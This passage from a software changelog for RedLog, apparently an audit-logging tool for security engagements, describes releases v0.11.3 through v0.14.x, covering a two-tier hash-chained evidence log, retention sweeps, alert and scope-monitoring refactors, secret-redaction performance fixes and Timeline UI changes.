- Disabled at 0.25 opacity when there are no logged rows to hide AND
  it's off; stays clickable when active so operators can turn it off
  after all logged rows scroll out.
- Missing-tier fallback treats a row as chained (matches v0.14.0's
  TierBadge convention + what the audit chain contains on disk), so
  historical pre-v0.13 rows survive.
- i18n keys in en.json + zh-TW.json.

Still deferred to a follow-up (or v1.0.0):
- §9.4 StatusBar click-through (row count opens the chip)
- §9.5 Settings chain-health card (logged-count + last-fed timestamp)

Dogfood-verified from both dev build + shipped DMG. PR #13.

## v0.14.0 — 2026-08-19

**Timeline classifier now visible on every row.** Closes the §9.1 spec
deviation flagged during the v0.13 code review — v0.13.1 shipped the
tier badge in the detail panel only, so reviewers scrolling the timeline
had to click each row to check whether it was `chained` (audit chain,
signed, anchored) or `logged` (supporting evidence).

Now every event row carries a hair-thin `⛓` (chained) or `⌇` (logged)
glyph right after the timestamp, matching the design doc placement.
Chained rows render zinc-700 (very subtle — 99%+ of rows are chained
and shouldn't fight for attention); logged rows get zinc-400 so the
exception stands out at a glance.

The detail-panel chip (icon + label) is unchanged; both variants now
share one `TierBadge` component so the classes and tooltip can't drift
apart. Missing-tier fallback: pre-v0.13.0 rows are rendered as chained,
matching what the audit chain actually contains.

No behaviour change to the DB, IPC contract, or existing events —
purely a Timeline UI polish. PR #12.

Still deferred to a later v0.14 point release (or v1.0.0):
- §9.2 auditor-view filter chip
- §9.5 Settings chain-health card (logged count + last-fed timestamp)
- §8.3 bundle manifest fields (`pruneWatermark`, `retentionPolicy`)
- `retention.loggedTier.maxSizeGb` / `maxRowCount` ceiling wire-up

## v0.13.2 — 2026-08-19

**Six code-review fixes that landed across the three v0.13 PRs.** Two real
bugs, two dead-code deletions, two API-surface honesty passes. Full
review report on PRs #9 / #10 / #11.

### PR #9 (alert subsystem, `70a43a9` + `f099a27`)

- **`surface.ts` — `ip_verdict_kind` was writing the union discriminator
  (`v.kind`, always `'ip'`) instead of the classified value (`v.value`).**
  Every `ip_verdict` event silently landed with the same literal string.
  Downstream filters that keyed on the field (StatusBar badge tooltip,
  scope-adherence, v0.13 tier classifier) saw one bucket where there
  should have been five. Regression covered by
  `test/alert/ip-event-fields.test.ts`.
- **`secret-redaction.ts PREFILTER_RE` — a literal space in the `[=: ]`
  char class matched every prose sentence** and fell through to all
  eight regex passes, defeating the 90%-skip claim on the common path.
  Prefilter is now keyword-based (`api[_-]?key|token|password|bearer|
  AKIA|sk[-_]|BEGIN|eyJ|ghp_|glpat`) — a strict superset of every
  pattern, verified entry-by-entry.
- Deleted dead `AlertRuntime.onScopeVerdict` (no callers, leaked a
  no-op unsubscribe on a permanently-registered surface) and a shadowed
  local `type Authority` in `surface.ts`.
- Test tolerance: `test/hooks-manager.test.ts` unblocked from a pre-
  existing main-branch failure (mitmproxy install-guidance step added
  in commit `1645578`; asserted on `manualSteps[0]` where CI runners
  now see install-first).

### PR #10 (two-tier chain, `e9ac624`)

- **Deleted the unreachable `isLoggedTierIPVerdict` classifier branch.**
  Design doc §4.1 promised heartbeat routing (`ip_verdict_kind ===
  'unchanged'` → logged), but `IPPolicy.evaluate` at `policies.ts:143`
  dedups unchanged verdicts and never emits one — the branch was dead.
  Every `ip_verdict` that reaches `insertEvent` is a real state change
  and correctly falls through to the chained default.
  `test/db/tier-classifier.test.ts` rewritten to lock the new truth.
- **`REDLOG_LOGGED_RETENTION_DAYS=""` empty-string guard.** Prior code
  did `Number('') === 0`, passed `Number.isFinite && >= 0`, and silently
  switched to keep-forever — the exact silent-typo-vaporises-tier
  failure §7.2 wanted to avoid. Empty string now falls through to
  config default.
- **Dropped `maxSizeGb` + `maxRowCount` from `retention.loggedTier`
  config surface.** `sweepLoggedTier` reads only `keepDays`; an
  operator who set the ceilings got a silent no-op. Design §7.1
  reserves them for a follow-up; better to not surface a promise the
  code doesn't keep.

### PR #11 (two-tier UI polish, `752e6dd`)

- **`EventTier` + `EventTierFilter` shared type alias.** The
  `'chained' | 'logged' | 'all'` union was redeclared inline in five
  places (main / preload / env.d.ts / StatusBar / IPC handler). Now
  exported from `src/core/db/events.ts` and referenced via
  `import(...)` types at each boundary.
- **StatusBar tooltip formatter consistency.** Chained count uses i18n
  and logged count uses `.toLocaleString()`; the `title` tooltip used
  raw template literals without thousands separators. Tooltip now
  reads `1,234 chained · 89,201 logged` uniformly with the on-screen
  render.

### Deferred (v0.14 or v1.0.0)

- §9.1 per-row Timeline tier badge (currently detail-panel-only)
- §9.5 Settings chain-health readout (logged count + last-fed
  timestamp)
- §10.4 retention first-run banner (silent-prune-on-upgrade concern
  is muted because `events_logged` starts empty on migration, so the
  first sweep is a no-op)
- §8.3 bundle manifest fields (`pruneWatermark`, `retentionPolicy`)
- `maxSizeGb` / `maxRowCount` ceiling wire-up + summary event fields
- Extra spec tests: §11.3 verify-ignores-logged, §11.5 cross-tier
  `_causes` links, §11.7 schema drop-and-recreate, §12.9 sweep-during-
  export WAL isolation

## v0.13.1 — 2026-08-19

**Two-tier UI polish** — the audit-story visibility promised by v0.13.0.

- **StatusBar chained · logged split.** Row-count tick shows both tiers
  when logged is non-zero (`8,142 · 190,341`) with a hover tooltip that
  spells out "chained (audit chain) · logged (supporting evidence)".
  Pre-v0.13 projects with an empty logged tier still show the
  single-number shape they always had — no visual change until the
  first mitmproxy scan writes to `events_logged`.
- **Timeline detail-panel tier badge.** Selecting an event surfaces
  `⛓ chained` or `⌇ logged` next to the operator label. Tooltip
  explains the semantic ("hash-chained, signed, anchored" vs
  "supporting evidence — not hash-chained, not signed, not covered
  by the OTS anchor"). Answers the reviewer question "why isn't this
  row signed?" without them needing to read the docs.
- **`events:getCount` IPC extended** with optional `tier`
  (`'chained' | 'logged' | 'all'`). Preload + env.d.ts contract
  updated; legacy no-arg callers unchanged (still returns the chained
  count — every existing StatusBar / API / MCP call means that).
- **Live count updates**: `events.onNew` handler now inspects the
  incoming event's `tier` field to bump the correct counter.

Deferred to v0.14: auditor-view filter chip (Timeline shows chained
only when active), `redlog-cli --tier` flag. Both are additive on top
of the shipped v0.13 backend.

## v0.13.0 — 2026-08-19

**Two-tier evidence chain.** The audit chain now has a clearer story.

Shell commands, agent turns, markers, loot, cleanup, pivots, and scope
violations continue to be hash-chained, Ed25519-signed, and OTS-anchored —
the **chained** tier, primary evidence. DNS lookups, HTTP flow bookkeeping,
CDP console messages, agent thinking, and alert-bus heartbeats now write to
a separate `events_logged` table — the **logged** tier, supporting footprint.

Bundles carry both as separate files (`events.jsonl` + `events_logged.jsonl`);
the verifier walks the chained tier only. The audit story stops asking the
reader to take every DNS heartbeat as seriously as every shell command.

Design docs (already committed on PR #9): [`DESIGN-two-tier-chain.md`](docs/DESIGN-two-tier-chain.md) + [`DESIGN-logged-tier-retention.md`](docs/DESIGN-logged-tier-retention.md).

### Phase 1 — core (`794873d`)

* Schema: additive `CREATE TABLE events_logged` + 5 indexes. No append-only
  trigger by design — retention is a first-class DELETE.
* Classifier: `classifyTier(agentType, data)` — 12 logged tuples + the
  `system.ip_verdict` data-dependent special case (`unchanged` tick → logged;
  any other kind → chained real state change).
* Dispatch: `insertEvent` splits into `insertChainedEvent` (unchanged
  historical body — every existing invariant preserved) + `insertLoggedEvent`
  (short path, no hash / sign / dedup / clock-check).
* Read: `queryEvents({ tier })` UNION ALL; `queryEventById` checks both
  tables (chained-first on collision); `getEventCount({ tier })` (default
  `chained` for anchor callers).
* Row shape: `RedLogEvent.tier?: 'chained' | 'logged'`; `rowToEvent`
  stamps from SELECT hint.
* Capture-health: `lastEventFor` takes max of both tables (mitmproxy on
  logged tier would otherwise show as `idle`).

### Phase 2a — bundle export (`4f6ab6c`)

* `bundle-export.ts` writes a new `events_logged.jsonl` in insertion order,
  sanitization swaps apply, sha256 lands in `manifest.files`.
* `bundleVersion` bumped 1 → 2. `manifest.tiers = { chained, logged }`
  populated from head + logged count.
* Bundled README explains the primary/supporting split.
* `tools/redlog-verify.py` recognises `bundleVersion`, detects
  `events_logged.jsonl`, reports its row count with the "not verified —
  supporting evidence" note. v1 bundles verify unchanged.

### Phase 2b — retention (this commit)

* `sweepLoggedTier(cfg, ids)` in `retention.ts` — age-based DELETE keyed
  on `created_at` (clock-drift-immune). Batched (5000-row) so a 40 GB
  sweep doesn't stall WAL. Respects `eventBus.paused` for symmetry with
  insertEvent. Fires one chained `system.retention_pruned_logged` summary
  on `count > 0` (mirrors `cast_pruned` non-empty convention).
* Config: `retention.loggedTier.{ keepDays, maxSizeGb?, maxRowCount?,
  sweepIntervalHours }`. Default `keepDays: 30` — the first non-zero
  retention default RedLog ships (design §4.2: logged is the first
  non-primary artifact, so 30d is not policy inconsistency).
* Env override: `REDLOG_LOGGED_RETENTION_DAYS` for CI / air-gapped.
* main/index.ts runs the sweep on project open AND on a periodic 24h
  timer (design §5.1: cast/screenshot sweep runs only on open, but
  logged-tier can grow 20-40 GB DURING a nine-hour day).
* `stopProject` clears the timer.

### Behavioural invariants preserved

- **Chain integrity across interleaved tiers** — locked in
  `logged-insert.test.ts`: chained row B's `prevHash` still equals chained
  row A's `hash` after 3 logged rows in between.
- **Anchor count semantics** — `getEventCount()` still defaults to
  chained-only. The chain-anchor code path is untouched. `verifyChainFull`
  still walks `events` only.
- **Legacy rows** — every pre-v0.13 row stays chained, verifies under the
  same shape ladder. Zero data migration.

### Test coverage (+39 tests, 630/630 green)

* `test/db/tier-classifier.test.ts` — 12 cases: chained defaults, every
  logged tuple, ip_verdict data-dependence, fail-safe unknown
* `test/db/logged-insert.test.ts` — 7 cases: dispatch to correct table,
  logged row shape, chain event count stays chained-only, chain
  integrity survives interleaved logged inserts, queryEvents union,
  queryEventById tier-first, operator required
* `test/bundle-two-tier.test.ts` — 6 cases: both files present,
  bundleVersion + tiers, logged rows have no chain columns, empty
  tiers bundle, README explains split, manifest.files entry
* `test/retention-logged-tier.test.ts` — 11 cases: empty no-op, keepDays=0
  no-op, age-based delete, summary event fires on count > 0, does NOT fire
  on count = 0, chain table untouched, respects pause, env override,
  batched delete over 100 rows, no operator = no-op, summary has no
  `_causes`

### What ships (Phase 2c / UI) deferred to v0.13.1

- Timeline tier badge (⛓ / ⌇), auditor-view filter chip, StatusBar
  row-count split. These are UI-only follow-ups; the core audit story
  is complete at v0.13.0.
- `redlog-cli` `--tier` flag on query / export commands.



## v0.12.2 — 2026-08-18

**Four more wins from the audit + a design doc for v0.13's two-tier chain.**

### 1. `eventBus.publish` fanout deferred via `queueMicrotask`

Before: publish synchronously called every listener on the writer's stack —
renderer IPC broadcast + deconfliction webhook + AlertBus surface fan-out
(4 policies × 5 surfaces in the v0.12.0 shape). Any listener that did real
work (webhook fetch queue, IPC serialize) charged the caller for it.

After: publish schedules the fanout via `queueMicrotask`. Caller returns
immediately after the DB insert; listeners drain on the next microtask
tick (still same event loop turn, before I/O). Ordering between two
`publish()` calls is preserved (microtasks are FIFO). Pause check stays
synchronous — a listener joining mid-microtask must still see the same
"paused" state the writer saw.

Zero visible change; removes a latent stacking hazard as more subscribers
land.

### 2. `secret-redaction` prefilter

Before: `redactSecrets` ran 8 regex `.replace()` calls on every string —
including plain-prose agent turn bodies. At 100 tool_result turns per
minute that's 800 wasted regex passes.

After: one anchored regex tests for any pattern-trigger substring
(`=`/`:`/space/`AKIA`/`sk-`/`sk_`/`BEGIN`/`eyJ`/`ghp_`/`glpat`); if none
present, skip the 8 passes entirely. Golden-input parity preserved (17
existing fixtures still pass); +2 tests: prefilter fast path + regression
guard that every real secret still redacts (catches a future prefilter
tightening that silently drops a pattern).

### 3. `deepRedactStrings` per-tool allowlist (`redactToolInput`)

Before: `tool_call` events ran `deepRedactStrings` over the ENTIRE
`tool_input` tree on every turn — including `Read`'s numeric `offset`/`limit`
and `file_path` (path strings never contain the secrets we scan for).

After: `TOOL_INPUT_SCAN_FIELDS` maps `toolName → Set<field>` of which
top-level fields need scanning. `Read`/`Glob` scan nothing (all metadata);
`Bash` scans only `command`; `Edit` scans `old_string`+`new_string`;
`WebFetch` scans `prompt`. Unknown tools fall back to full-tree scan (safe
default). New `redactToolInput(toolName, input)` helper. +9 tests.

### 4. Timeline `maxZoom` + `timeStart/timeEnd` sorted-array fast path

- `timeStart`/`timeEnd`: `events` is already sorted by `eventCompare`, so
  min = `events[0].timestamp`, max = `events[last].timestamp`. Only markers
  with `atTimestamp` can point outside that window — scan only those
  (typically <20 rows) to widen the bounds. On a 131k-event project this
  drops from O(N) with a per-event `displayTs()` call to O(N) with just
  an `agentType` check + O(markers) work.
- `maxZoom`: inline `displayTs` (99%+ of events are non-marker so the
  function call was pure overhead), and short-circuit once the running
  tightest gap crosses the `MAX_TRACK_W` ceiling — no denser gap can
  raise the zoom ceiling.

### Design doc: `docs/DESIGN-two-tier-chain.md` (v0.13 preview)

831-line doc for the two-tier evidence chain landing in v0.13. Recommends
a separate `events_logged` table (over a `chained BOOLEAN` column) so the
append-only triggers on `events` stay inviolate. Includes tier
classification for every real `(agent_type, subtype)` in the codebase, the
`_causes` cross-tier rule (allowed — soft pointer), verifier / export
bundle / renderer changes, migration story, and open questions
(plugin-contributed default tier, logged-tier retention, webhook forwarding).
Not implementation — decision point before v0.13.

## v0.12.1 — 2026-08-18

**Three real perf wins that were hiding in the write path.**

A performance audit (see `docs/PERF_AUDIT_v0.12.md` if it exists — otherwise
the branch history) surfaced three concrete defects. All three ship together.

### 1. `signEvent` re-reads the operator's key file on every insert (**biggest**)

Every `insertEvent` was doing 2× `fs.existsSync` + 2× `fs.readFileSync` + JWK
parse of both key halves — purely to re-load the operator's key file **that
we ourselves had just written**. At a 200 evt/s mitmproxy burst that was
~800 syscalls/s + 200 `crypto.createPrivateKey` calls, dominating the sign
latency at ~50 µs when the raw Ed25519 sign itself is ~15 µs.

Fix: per-operator `KeyObject` cache in `signing.ts`. Cache hit path is bare
Ed25519. `generateOperatorKeyPair` invalidates any prior negative-cached
entry for the same id. New `resetSigningCache(operatorId?)` export for
callers that rotate keys or wipe the keys dir. **7 new tests** cover the
positive path, negative caching, cache invalidation, and the
generate-after-negative-cache case.

Expected impact: **sign latency ~50 µs → ~15 µs**; reclaims ~7 ms/s of
main-thread time at 200 evt/s and drops ~400 syscalls/s.

### 2. `redact()` re-compiled every denylist regex per token

`matchesAny` compiled `new RegExp(p.slice(1, -1))` inside its inner loop.
With a 20-entry regex denylist × 100 tokens per shell command_end stdout
(the size a real `redlog-run` output easily reaches) that was **2000 fresh
`RegExp` constructions per event**. `effectiveRules` also allocated two
arrays + two `Set`s per `getRules()` call.

Fix: cached `CachedRules` in `redaction.ts` holds precompiled patterns for
both allowlist and denylist. Cache invalidates on `configureRedaction` /
`registerRedactionRules` / `unregisterRedactionRules`. Callers that pass a
NEW rules object (api-server merges `lootValues` into the denylist per
shell event) compile those local lists **once** at redact-time, not per
token. **6 new tests** cover literal/regex denylist, allowlist precedence,
cache invalidation on all three write paths, and the per-call rules-object
path api-server actually uses.

### 3. Timeline `recentEvents` walked the whole event array to look at the last 50

`events.filter(...).reverse().slice(0, 50)` scans N events, filters M into
a new array, reverses that whole M-element array, then throws away all but
the last 50. On a 131k-event project that paid O(N) every render just for
the tail. Because `view.left`/`view.width` are in the memo's dep list,
this ran on every scroll frame while the operator dragged the timeline.

Fix: walk from the tail and short-circuit at 50 matches. The
scrolled-window path also short-circuits at `d < from` (events are
time-sorted, so nothing older will be in-window). Empty-window fallback
preserved.

Expected impact: **~500 µs → sub-µs** per render at 131k events.

### Deferred to later (mentioned in the audit, not urgent)

- `mitmproxy-addon.py` thread-per-request → single queue + keep-alive
  HTTPConnection. Real audit trap (slow RedLog stalls the proxy) but
  needs Python addon work; separate PR.
- Timeline `maxZoom` / `timeStart` full-array scans → maintain running
  min during binary-insert; medium value.
- `deepRedactStrings` whole-tree walk on every tool_call → per-tool
  field allowlist; medium value.
- **Two-tier chain** (`chained` vs `logged` events) — a design change,
  not a defect fix. Worth a design doc for v0.13 or v1.0. Current write
  path handles our real workload (200 evt/s peak) comfortably; the tier
  system is about audit-story honesty (a DNS storm isn't sworn to; the
  shell command that fetched it is) more than throughput.

## v0.12.0 — 2026-08-18

**Alerts stop being two hand-wired monitors and start being a subsystem.**

Before: `ip-monitor.ts` and `scope-monitor.ts` each carried their own classify()
+ their own emit path + their own state. Adding a new alert kind meant copying
the shape and wiring a third monitor into main by hand. The second time that
happened it stopped scaling.

Now: **producers → bus → policies → surfaces**. Producers observe
(`IPSignalProducer` polls the address; the shell/http/dns/agent-tool lanes hand
a `TargetHitSignal` to the bus). Policies classify (`IPPolicy` maps to five
verdict values, `ScopePolicy` to a four-rung distance ladder). Surfaces do side
effects (`ChainEmitter` writes the audit event, `BadgeSurface` drives the
StatusBar, `WebhookForwarder` posts to deconfliction, `AdherenceCounter` tallies
the "247 targets, 244 in scope" report, `ViolationLog` feeds the ScopePanel).

Two new alert kinds land at the same time, because the subsystem finally makes
them cheap: `CombinedPolicy` escalates when a non-clean IP verdict and a
non-clean Scope verdict co-occur within 30s (the two ways an engagement can go
sideways at the same moment); `BurstPolicy` collapses N-in-T scope hits of the
same distance into a single burst signal (a 200-request scan doesn't turn the
badge into a strobe light).

The vocabulary is imported cleanly from ea's `ALERT-ROLES.md` — every verdict
declares an **authority tier** (`fact` / `inferred` / `unknown`) so a whitelist
miss (fact) never gets silenced by a preference toggle that's supposed to
suppress inferences, and the five-verdict IP matrix means the A-9 false-green
bug (blacklist configured, no whitelist, IP misses both → the old code
mislabelled that as `safe`) is no longer reachable.

* `src/core/alert/` — the whole subsystem in five files (`signal`, `policy`,
  `policies`, `surface`, `bus`) plus `index` — public exports only from `index`
* `src/main/services/producers/ip-signal-producer.ts` — polls external + local
  address, holds the 3-in-a-row confirmation window, dispatches every tick
* `scopeSignalFor(agentType, data)` in `api-server.ts` routes every incoming
  event to a `TargetHitSignal` when it carries a checkable host — shell
  `command_start` (source=shell), scanner `http_request_start` (source=http),
  dns `dns_query` (source=dns). Everything else no-ops.
* `configureAgentTailer({ scopeDispatch })` hook — the tailer extracts a
  target from every `agent.tool_call`'s `tool_input` (URL parsed for
  hostname, shell-shaped strings through the target-extractor, absolute
  paths + free text skipped) and hands it to the alert bus with
  source=agent_tool. This closes the last silent lane: a Claude session
  hitting an out-of-scope host now shows up in the scope report
* `src/main/services/alert-runtime.ts` — one convenience wrapper that bundles
  bus + policies + surfaces + producer; main sees `alertRuntime.configure(cfg)`
  and doesn't touch the internals
* 42 unit tests locking the five-verdict matrix, D1-D4 ladder, combined
  correlation window, burst cooldown, bus dispatch + error isolation +
  derived-policy recursion cap
* **Deleted**: `src/core/ip-monitor.ts`, `src/core/scope-monitor.ts`,
  `test/ip-monitor.test.ts`, `test/ip-monitor-dns.test.ts`,
  `test/scope-monitor.test.ts`

**Semantic changes** (visible in the chain):
* `system.ip_transition` events are gone — `system.ip_verdict` replaces them,
  written once per real verdict change with `authority` + `severity` + verdict
  value + modifiers (`settling`, `stale`, `list_conflict`) as first-class
  fields
* `system.scope_violation` gains `distance` (`in_scope` / `excluded` /
  `adjacent_subnet` / `adjacent_domain` / `unrelated`) and `authority` — old
  events had `reason: 'excluded_target' | 'out_of_scope'` only
* `system.combined_alert` and `system.burst_alert` are new event subtypes

**Behaviour changes** (visible in the UI):
* The StatusBar's tricolor badge (green/amber/red) maps from five verdicts:
  `safe`/`presumed_safe` → green, `off_profile`/`exposed` → red, `unknown` →
  amber. Same shape you're used to; the underlying vocabulary is richer
* Chain integrity is not verified across this refactor — v0.12.0 pre-release,
  the user waived the invariant. Nothing in production yet.

## v0.11.7 — 2026-08-10

**The Timeline stops recomputing everything sixty times a second.**

### 1. Per-batch work (W19)

Every incoming batch replaces the events array, which invalidates every memo on
the panel. Measured on a real 131,833-event project:

| | |
|---|---|
| `searchIndex` | **126 ms** |
| `effectsById` | 33 ms |
| `laneEvents` | 18 ms |
| `maxZoom` | 11 ms |
| **per flush** | **~191 ms** |

Scheduled on `requestAnimationFrame`, so the panel was being asked for 191 ms
of work sixty times a second. It spends every frame recomputing and none of it
painting.

**The search index is now built only while a filter is active.** It was the
most expensive thing on the panel by a factor of three — nine string coercions,
a join, a lowercase and an `eventTitle()` call per event — and it ran whether
or not anything was being filtered, which is almost always. One comparison when
idle; unchanged when typing, since the query is already debounced.

*(The comment there claimed this was "cheap for ≤ 5k events" and that the dim
path dominated above that. At 131k it dominated everything. Measured, not
assumed — the note has been corrected.)*

**Flushes coalesce once the set is large.** Under 5,000 events a frame-accurate
flush is imperceptible and worth keeping: a live tail should look live. Above
it, ~4 Hz costs at most a quarter-second of staleness on a view whose own
freshness badge counts in seconds, and hands the frames back.

Together: **191 ms → 68 ms per flush**, at 1/15th the rate.

### 2. Session band labels stopped stacking (V11)

Every band drew its label at its own top-left, so two terminals open at once —
a shell and a listener, the normal case — put both labels in the same few
pixels and neither was readable.

Overlapping bands are now assigned rows by greedy interval colouring over their
x-order, with a label's width of clearance rather than just the band's, so the
text doesn't collide either. Non-overlapping bands all stay on row 0, which is
the common case. A band too narrow to hold its label drops it — a 60px label
bleeding out of a 4px band is worse than none.

### Tested

- 541/541 unit (+5). `test/timeline-flush.test.ts` asserts the guard sits
  *before* the loop, that the index still rebuilds when the query changes
  (making it lazy without that dep would leave it empty forever), and the
  band-row colouring. All properties that regress silently.
- 47/47 E2E.

## v0.11.6 — 2026-08-10

**The last four Timeline presentation findings.** AUDIT's presentation tier is
now closed.

### 1. Idle stretches can be skipped (V7)

Time on the track is strictly linear, which is honest but wastes the screen: a
two-hour lunch takes the same width as two hours of contact, so thirty minutes
of dense work gets a tenth of the track and most of it shows nothing. Zooming
in to read the burst then scrolls its context off the sides.

A **skip idle** chip collapses any stretch longer than ten minutes with no
events down to 48px, drawn as a hatched break carrying its duration — `⋯2h15m`.
Everything else keeps its proportion.

**Off by default, and visibly on when enabled.** A compressed axis is no longer
proportional, and for an audit tool "the gap you are looking at is not to
scale" has to be the operator's explicit choice, announced on screen. A
discontinuity the operator cannot see would be worse than the space it
reclaimed, because every later reading of the axis would be silently wrong.

Two implementation notes worth recording, both found by driving it:

- **Gap detection runs whether or not compression is on.** Gating it on the
  toggle made the chip that turns it on unreachable — it only renders when
  there is something to compress.
- **The viewport is re-anchored across the toggle.** `TRACK_W` does not change
  when compression flips, so a fixed `scrollLeft` would leave the operator
  looking at empty track while everything moved beneath it. The centre
  timestamp is captured and restored.

All six screen→time conversions now go through a shared `fromX`, the inverse
of the same piecewise mapping the track draws with.

### 2. The track fills the window (V8)

`BASE_TRACK_W` was a flat 2000px, so at zoom 1 a 2560px or 4K display got a
track narrower than the space available and a band of empty panel beside it.
It is now a floor: `max(2000, container)`. A wide window shows more time
instead of more nothing.

### 3. Dense bursts can be pulled apart (V13)

The zoom ceiling was a flat 6. A burst of thousands of events inside one second
— a scanner run, an agent tool loop — collapses into a single cluster, and no
amount of zooming could separate it: the popup lists 50 and **the rest were
unreachable through the UI entirely**. They were in the chain and in the
export, just not viewable.

The ceiling now derives from the tightest gap between two events in the same
lane: enough zoom to put a cluster width between them. Sparse projects keep a
ceiling near 6 — there is nothing to gain — and a dense burst raises it as far
as that burst needs. Viewport virtualisation (v0.11.1) is what makes a wider
track affordable.

### 4. Event dots are reachable by keyboard (V9)

They were plain `div`s with a click handler: no role, no label, no tab stop.
The existing ↑/↓ walk only engaged **after** a mouse click had already selected
something, so a keyboard-only operator could not reach the track at all, and a
screen reader saw nothing.

Now `<button>` with an `aria-label` carrying the timestamp, title and any
emphasis. Roving tabindex — only the selected dot (or the first, when nothing
is selected) is a tab stop — so Tab crosses the track in one press rather than
stepping through every visible node, and ↑/↓ takes over from there.

### Tested

- 536/536 unit (+9). `test/timeline-geometry-units.test.ts` asserts the
  geometry properties against the source: these regress silently — the app
  keeps working, it just wastes the screen or refuses to zoom — and staging
  them in E2E needs a 4K window and a thousand-event burst.
- 47/47 E2E (+3): the button role and roving tabindex, the chip appearing only
  when there is something to skip, and compression collapsing the gap while
  keeping the operator in place.

## v0.11.5 — 2026-08-10

**Opening a transcript-heavy project stopped stuttering.** One query, run once
per session instead of once per project.

### The tailer re-seeded its parent map per session

When a project opens, every agent session RedLog has ever seen re-registers so
the tailer can resume without duplicating history. Each registration ran:

```sql
SELECT id, json_extract(data,'$.transcript_uuid')
  FROM events
 WHERE agent_type = 'agent'
   AND json_extract(data,'$.session_id') = ?
   AND json_extract(data,'$.agent')      = ?
```

No index can serve a `json_extract` predicate, so each one scanned the whole
`agent` bucket. On a real engagement that bucket is 131,774 rows and the query
takes **167 ms** — and the project has **1,075 distinct agent sessions**.

**1,075 × 167 ms = 180 seconds of blocked main process**, synchronous, on open.
That is the stutter.

Building the same map in one pass takes **309 ms** for all 128,968 rows with a
`transcript_uuid`. Slices are handed to sessions and deleted as they are
claimed, so the index does not sit alongside the per-session maps it feeds, and
it is dropped in `stopHost()` — the project boundary — so ids from one
project's chain can never seed another's.

### On the other candidate

`recoverOrphanSessions` also runs on open and looked expensive. It is not:
2.9 ms on the same database. An earlier measurement of ~360 ms came from a
benchmark that reconstructed the query without its `agent_type = 'shell'`
filter, which made it scan all 131k rows instead of the 34 shell ones. The real
query was never the problem and was left alone.

`initDB` is ~600 ms on first open of an existing project — one-off index
creation for the composite and partial indexes added in v0.9.8 / v0.9.9, paid
once per database.

### Tested

- 502/502 unit (+4). `test/tailer-seed.test.ts` asserts the index hands each
  session exactly what the per-session query would, keys on agent as well as
  session so two agents never cross-seed, and that the cost is one scan rather
  than N — compared as a ratio, not a wall-clock threshold.
- 44/44 E2E.

## v0.11.4 — 2026-08-10

**The track now says what it means without being clicked.** Six presentation
findings from `docs/AUDIT-2026-08-08.md`, all of them about the Timeline
spending its visual budget on the wrong things.

### 1. Severity and scope violations were invisible (V3)

A `critical` marker rendered **identically** to an `info` one — severity
appeared only as a text prefix inside the tooltip — and a scope violation was
distinguished solely by being routed to its own lane, in a red byte-identical
to the marker lane's. Meanwhile chain integrity, which is rare and already
announced by a banner across the top, had a badge, a ring *and* a red band
behind it.

That is backwards for this product. The two things an operator scans a track
for are *did I go out of bounds* and *what did I flag as serious*.

Encoded as **shape**, not more colour — eighteen lane hues are already past
what anyone reliably distinguishes, and shape survives a colour-blind operator
and a glance at the far edge of the screen:

| | |
|---|---|
| scope violation | diamond, 25% larger — out of bounds is categorical |
| critical marker | hollow ring, 50% larger — reads as an outline |
| important marker | larger circle |
| everything else | circle |

The tooltip names the emphasis too, so shape is never the only channel.

### 2. Two lanes were the same colour (V1, V2)

`marker` and `scope` were both `#ef4444` — the two lanes an operator most needs
to separate — with `cleanup` a shade away. And the palette was raw Tailwind
values, so the track was the most saturated surface in an app that
deliberately desaturates everything else (`tailwind.config.js`: high
saturation on near-black vibrates).

Rebuilt so hue carries the lane **family** — execution, network, evidence,
findings, plumbing — and the red family is spread far enough apart to separate
side by side. Every value now sits inside the same desaturated band as the rest
of the app.

`test/lane-colours.test.ts` asserts the invariants: no duplicates, a minimum
pairwise distance, and a saturation ceiling. None of them are visible to a
rendering test — empty lanes auto-collapse, so the DOM never shows all eighteen
at once, which is exactly how two of them drifted into the same hex.

### 3. The event list ignored where you were looking (V5)

It showed "the last 50 events, always". Pan back three hours to investigate
something and the list underneath still showed what happened thirty seconds
ago — a break in the middle of the one workflow the panel exists to support.
It now follows the viewport, falling back to the tail when the whole track is
on screen, which is also what you want while following live.

### 4. Smaller things

- **Filtered-out dots were still clickable (V10).** They only lost opacity,
  keeping their full hit box, so clicking "nothing" opened a detail panel for
  an event the filter had just excluded — which reads as the filter being
  broken.
- **Cross-midnight axis labels (V6).** A three-day engagement showed several
  indistinguishable `09:11` ticks. Once the span crosses a day, the first tick
  and every tick that starts a new date carry the date.
- **`{n} Attack Timeline` (W13).** `timeline.title` was being used as a count
  noun in two places. `timeline.events` already existed.

### Tested

- 498/498 unit (+4, the palette invariants).
- 44/44 E2E (+3): the diamond, the severity sizes and fills, and the tooltip
  naming the emphasis.

## v0.11.3 — 2026-08-10

**`chain_sample_broken` root cause found. It was field order — nothing was
corrupt.**

Open since v0.7.5. The background sampler kept flagging a 2026-08-01
`system/ip_transition` row whose hash matched none of the six known shapes, and
v0.7.6 could only soften the symptom by showing the row's age so an operator
could tell it was not a fresh regression. The deferred note assumed a corrupted
row.

### What it actually was

`JSON.stringify` serialises in **insertion order**. Commit `33a2c86` built the
hash from the event literal itself:

```js
const event = { …, targetId, data, prevHash, createdAt }
sha256(JSON.stringify({ ...event, hash: undefined, prevHash }))
```

so `prevHash` sits **before** `createdAt`. `buildHashShapes` reconstructs that
era as `{ ...v01, prevHash }`, which appends it **after**. Same fields, same
values, different bytes, different hash. `f1f7c70` then appended `monotonicNs`
and `ntpOffsetMs` to the same literal, producing a second ordering with the
same property.

Every row written between `33a2c86` and the move to `canonicalStringify`
verifies under those orderings and no other — which is a substantial slice of
any project from that week.

Two shapes added, `v0.2-inline` and `v0.6-inline`. Ordering only matters for
the `JSON.stringify` shapes; `canonicalStringify` sorts keys, which is exactly
why it was adopted in v0.6.88.

### How it was found

By re-deriving the shape from the commit that wrote the row, rather than
guessing at corruption. Reconstructing `33a2c86`'s literal and re-hashing the
flagged row reproduced the stored digest exactly, where the current `v0.2`
shape differs from the first byte.

Verified against a real 28,338-event operator project:

| | before | after |
|---|---|---|
| `verifyChainFull` | stops at row **108** | **ok, 28,338 walked** |
| rows unexplained by any shape | 28,231 | **0** |

A second, 131,833-event project was already clean — it postdates
`canonicalStringify` — and stays clean.

### Regression cover

`test/hash-shapes.test.ts` pins the real row's digest and asserts the key
ORDER of each shape. A refactor that tidies the field order in
`buildHashShapes` would silently un-verify years of chains while every object
stayed deep-equal, so an ordering assertion is the only thing that catches it.
The test also asserts that the current `v0.2` shape does *not* match the row —
both orderings were written, so both are needed, and the distinction must not
be simplified away.

### Tested

